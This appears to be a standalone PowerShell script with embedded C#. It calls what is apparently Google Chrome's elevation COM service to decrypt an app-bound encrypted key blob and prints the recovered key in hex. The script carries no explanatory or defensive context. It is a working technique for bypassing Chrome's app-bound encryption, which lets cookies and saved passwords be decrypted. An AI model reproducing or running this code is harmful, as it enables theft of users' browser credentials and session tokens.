
$ErrorActionPreference='Stop'
$b64='QVBQQgEAAADQjJ3fARXREYx6AMBPwpfrAQAAACTaRmy3phhOuUoBx7XclngQAAAAHAAAAEcAbwBvAGcAbABlACAAQwBoAHIAbwBtAGUAAAAQZgAAAAEAACAAAAC+9VF6I9v9cfwlesBV8E1q/I4JYhIF1vAQAsNE2/GgcgAAAAAOgAAAAAIAACAAAAAUslpIOqeCPo7tiF1SzuE/s0vBcW492PZrBSVzav0FdJABAACUk4j+IlpqaCZyw23mzWYH+95r/L8QbRaA4rCSHkOPg+K1u3c01TdMsdW+H6AmcLtD/zT2H3fx56nKOnlAYXGEPlw5oCVJvY/3UHUJmHzR6ljxTCXLB9AXawWM9rSLrP34iQCfheODw34iTgshVYrpvetPcue6IHFtCW2SIVyLMsMyqqCy6BtPF0GMDkxOPcs/cdvfExc4ana22dajVco8stgRG3AycH08gDD8+zG2T71GH5yj8g1Z6YtIDHMgtMCyPr8Vm3IcrD/KIE2n6DljvTXIJZs+oSP86vS24QztRBDIMZehFDrF5Kp6HnzIfcwrQB5/PnzYFu79gX77HSAvN4c9nwQQuf5B91KXG3SZpdCmZqs6/egOYC4ysCif/+UMwF+F2Gx0rzsYbJyvj9zciOzkdS8KCw1gLFYPppEVwDveRNco/aFJLB7adt+dy2zyMe4LCipTruCkD4l3I6jTk8YegGpIp4iuD+O8gsxFyxAbIZV5DxDHoKQTsCr1xTHXztuhHzDN2JVZqBIQnkG0QAAAAPGN/zNuHY/4ZyOe5KKLnEDLiPVn8+RzBfUuoarzZOYpeEavjh2JlQ7SgcqFTAWPBr/OZRiTMQG9HKVFvoJQi80='
$code=@'
using System;
using System.Runtime.InteropServices;
public static class AbE {
  [DllImport("oleaut32.dll")]
  public static extern IntPtr SysAllocStringByteLen(byte[] p, uint len);
  [DllImport("oleaut32.dll")]
  public static extern uint SysStringByteLen(IntPtr b);
  [DllImport("oleaut32.dll")]
  public static extern void SysFreeString(IntPtr b);
  [ComImport, Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
  public interface IElev {
    [PreserveSig] int RunRecoveryCRXElevated([MarshalAs(UnmanagedType.LPWStr)] string a, [MarshalAs(UnmanagedType.LPWStr)] string b, [MarshalAs(UnmanagedType.LPWStr)] string c, [MarshalAs(UnmanagedType.LPWStr)] string d, uint e, out IntPtr f);
    [PreserveSig] int EncryptData(int level, IntPtr pt, out IntPtr ct, out uint err);
    [PreserveSig] int DecryptData(IntPtr ct, out IntPtr pt, out uint err);
  }
  public static string Go(string s) {
    byte[] blob = Convert.FromBase64String(s);
    Type t = Type.GetTypeFromCLSID(new Guid("708860E0-F641-4611-8895-7D867DD3675B"));
    object o = Activator.CreateInstance(t);
    IElev el = (IElev)o;
    IntPtr inp = SysAllocStringByteLen(blob, (uint)blob.Length);
    IntPtr outp = IntPtr.Zero; uint err = 0;
    int hr = el.DecryptData(inp, out outp, out err);
    string res = "HRESULT=0x" + hr.ToString("X8") + " LASTERR=" + err + " OUTLEN=" + (outp==IntPtr.Zero?0:SysStringByteLen(outp));
    if (outp != IntPtr.Zero) {
      uint n = SysStringByteLen(outp);
      if (n>0 && n<256) { byte[] ob=new byte[n]; Marshal.Copy(outp,ob,0,(int)n); res += " KEYHEX=" + BitConverter.ToString(ob).Replace("-",""); }
      SysFreeString(outp);
    }
    SysFreeString(inp);
    return res;
  }
}
'@
Add-Type -TypeDefinition $code
[AbE]::Go($b64)
